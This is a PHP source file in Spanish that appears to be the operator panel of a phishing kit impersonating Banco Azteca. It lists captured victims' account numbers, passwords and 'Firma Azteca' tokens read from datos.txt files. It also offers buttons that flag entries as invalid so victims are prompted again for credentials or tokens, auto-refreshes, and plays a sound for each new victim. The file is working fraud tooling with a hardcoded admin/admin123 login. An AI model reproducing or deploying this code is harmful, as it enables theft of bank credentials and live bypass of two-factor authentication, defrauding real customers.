<?php
session_start();
$usuario_admin = "admin";
$clave_admin = "admin123";

// Manejo de acciones desde el panel
if (isset($_GET['accion'])) {
    $accion = $_GET['accion'];
    if ($accion === 'token_invalido') {
        file_put_contents("estado_token.txt", "invalido");
        file_put_contents("/tmp/estado_token.txt", "invalido");
    } elseif ($accion === 'login_invalido') {
        file_put_contents("estado_login.txt", "invalido");
        file_put_contents("/tmp/estado_login.txt", "invalido");
    }
    header("Location: panel.php");
    exit();
}

if (isset($_POST['login_user'])) {
    if ($_POST['login_user'] === $usuario_admin && $_POST['login_pass'] === $clave_admin) {
        $_SESSION['autenticado'] = true;
    } else {
        $error = "Credenciales incorrectas";
    }
}

if (isset($_GET['logout'])) {
    unset($_SESSION['autenticado']);
    header("Location: panel.php");
    exit();
}

if (!isset($_SESSION['autenticado'])):
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>Login Panel</title>
<style>
    body { font-family: Arial, sans-serif; background: #222; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
    .login-box { background: #fff; padding: 30px; border-radius: 8px; width: 300px; text-align: center; }
    input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ccc; border-radius: 4px; box-sizing: border-box; }
    button { width: 100%; padding: 10px; background: #17a54d; color: #fff; border: none; border-radius: 4px; font-weight: bold; cursor: pointer; }
</style>
</head>
<body>
    <div class="login-box">
        <h3>Panel de Control</h3>
        <?php if(isset($error)) echo "<p style='color:red; font-size:12px;'>$error</p>"; ?>
        <form method="POST">
            <input type="text" name="login_user" placeholder="Usuario" required>
            <input type="password" name="login_pass" placeholder="Contraseña" required>
            <button type="submit">Ingresar</button>
        </form>
    </div>
</body>
</html>
<?php exit(); endif; ?>

<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>Panel Profesional - Banco Azteca</title>
<meta http-equiv="refresh" content="5">
<style>
    body { font-family: Arial, sans-serif; background: #f4f4f4; margin: 0; padding: 20px; }
    .header { display: flex; justify-content: space-between; align-items: center; background: #fff; padding: 15px 20px; border-radius: 6px; box-shadow: 0 2px 5px rgba(0,0,0,0.1); }
    .table-container { margin-top: 20px; background: #fff; border-radius: 6px; box-shadow: 0 2px 8px rgba(0,0,0,0.15); overflow-x: auto; }
    table { width: 100%; border-collapse: collapse; text-align: left; font-size: 13px; }
    th, td { padding: 12px 15px; border-bottom: 1px solid #e0e0e0; }
    th { background: #17a54d; color: #fff; text-transform: uppercase; font-size: 11px; letter-spacing: 0.5px; }
    tr:nth-child(even) { background-color: #fafafa; }
    tr:hover { background: #f1f8f3; }
    .btn-accion { background: #d9534f; color: #fff; border: none; padding: 6px 10px; border-radius: 4px; cursor: pointer; font-weight: bold; text-decoration: none; display: inline-block; font-size: 11px; margin-right: 4px; margin-top: 2px; }
    .btn-accion:hover { background: #c9302c; }
    .btn-user { background: #f0ad4e; }
    .btn-user:hover { background: #ec971f; }
    .logout { background: #333; color: #fff; padding: 8px 15px; text-decoration: none; border-radius: 4px; font-size: 13px; }
    .badge-pend { color: #e67e22; font-weight: bold; background: #fef5e7; padding: 3px 8px; border-radius: 4px; }
    .badge-ok { color: #27ae60; font-weight: bold; background: #eafaf1; padding: 3px 8px; border-radius: 4px; }
</style>
</head>
<body>

    <div class="header">
        <h2>Panel de Control (Formato Excel Organizado) 🦆</h2>
        <div>
            <button onclick="reproducirSonidoPato()" style="padding: 8px 12px; background:#17a54d; color:#fff; border:none; border-radius:4px; cursor:pointer; margin-right:10px;">Probar Sonido 🔊</button>
            <a href="panel.php?logout=true" class="logout">Cerrar Sesión</a>
        </div>
    </div>

    <div class="table-container">
        <table>
            <thead>
                <tr>
                    <th>Fecha / Hora</th>
                    <th>Usuario / Cuenta</th>
                    <th>Clave</th>
                    <th>Firma Azteca / Token</th>
                    <th>Estado</th>
                    <th>Acciones</th>
                </tr>
            </thead>
            <tbody>
                <?php
                $lineas = [];
                if (file_exists("datos.txt")) {
                    $lineas = array_merge($lineas, file("datos.txt", FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES));
                }
                if (file_exists("/tmp/datos.txt")) {
                    $lineas = array_merge($lineas, file("/tmp/datos.txt", FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES));
                }

                $total_actual = count($lineas);
                $clientes = [];

                // Procesar y agrupar por usuario para evitar duplicados y unificar la fila
                if (!empty($lineas)) {
                    foreach ($lineas as $linea) {
                        // Extraer datos usando la estructura guardada
                        // Ejemplo: Fecha: 2026-10-02 03:01:26 | Usuario/Cuenta: 123 | Clave: 456 | ...
                        $partes = explode(" | ", $linea);
                        $datos_fila = [
                            'fecha' => '',
                            'usuario' => 'Desconocido',
                            'clave' => '',
                            'token' => 'Pendiente',
                            'estado' => 'Pendiente de Token',
                            'completo' => $linea
                        ];

                        foreach ($partes as $parte) {
                            if (strpos($parte, 'Fecha:') !== false) {
                                $datos_fila['fecha'] = trim(str_replace('Fecha:', '', $parte));
                            }
                            if (strpos($parte, 'Usuario/Cuenta:') !== false) {
                                $datos_fila['usuario'] = trim(str_replace('Usuario/Cuenta:', '', $parte));
                            }
                            if (strpos($parte, 'Clave:') !== false) {
                                $datos_fila['clave'] = trim(str_replace('Clave:', '', $parte));
                            }
                            if (strpos($parte, 'Firma Azteca / Token:') !== false) {
                                $datos_fila['token'] = trim(str_replace('Firma Azteca / Token:', '', $parte));
                                $datos_fila['estado'] = 'Completado';
                            }
                        }

                        // Guardar o actualizar el cliente único por su número de usuario
                        $usr_key = $datos_fila['usuario'];
                        // Si ya existe pero este registro tiene el token y el anterior no, lo actualizamos con la info más completa
                        if (!isset($clientes[$usr_key]) || $datos_fila['token'] != 'Pendiente') {
                            $clientes[$usr_key] = $datos_fila;
                        }
                    }

                    // Mostrar ordenado por los más recientes
                    $clientes = array_reverse($clientes);

                    foreach ($clientes as $usr => $info) {
                        echo "<tr>";
                        echo "<td>" . htmlspecialchars($info['fecha']) . "</td>";
                        echo "<td><b>" . htmlspecialchars($info['usuario']) . "</b></td>";
                        echo "<td>" . htmlspecialchars($info['clave']) . "</td>";
                        echo "<td><span style='font-family:monospace; font-size:14px; color:#d9534f; font-weight:bold;'>" . htmlspecialchars($info['token']) . "</span></td>";
                        
                        if ($info['token'] == 'Pendiente') {
                            echo "<td><span class='badge-pend'>Pendiente Token</span></td>";
                        } else {
                            echo "<td><span class='badge-ok'>Token Recibido</span></td>";
                        }

                        echo "<td>";
                        echo '<a href="panel.php?accion=token_invalido" class="btn-accion">Solicitar Token</a>';
                        echo '<a href="panel.php?accion=login_invalido" class="btn-accion btn-user">Reintentar User/Clave</a>';
                        echo "</td>";
                        echo "<tr>";
                    }
                } else {
                    echo '<tr><td colspan="6" style="text-align:center; padding: 20px; color:#777;">No hay registros capturados todavía.</td></tr>';
                }
                ?>
            </tbody>
        </table>
    </div>

    <!-- SCRIPT DE AUDIO Y DETECCIÓN -->
    <script>
        function reproducirSonidoPato() {
            try {
                const audioCtx = new (window.AudioContext || window.webkitAudioContext)();
                const osc = audioCtx.createOscillator();
                const gain = audioCtx.createGain();
                
                osc.type = 'sawtooth';
                osc.frequency.setValueAtTime(150, audioCtx.currentTime);
                osc.frequency.exponentialRampToValueAtTime(80, audioCtx.currentTime + 0.15);
                osc.frequency.exponentialRampToValueAtTime(200, audioCtx.currentTime + 0.3);

                gain.gain.setValueAtTime(0.3, audioCtx.currentTime);
                gain.gain.exponentialRampToValueAtTime(0.01, audioCtx.currentTime + 0.35);

                osc.connect(gain);
                gain.connect(audioCtx.destination);

                osc.start();
                osc.stop(audioCtx.currentTime + 0.35);
            } catch (e) {
                console.log("Audio bloqueado por el navegador");
            }
        }

        let totalAnterior = localStorage.getItem('total_registros') || 0;
        let totalActual = <?php echo $total_actual; ?>;

        if (totalActual > totalAnterior && totalAnterior != 0) {
            reproducirSonidoPato();
        }
        localStorage.setItem('total_registros', totalActual);
    </script>
</body>
</html>
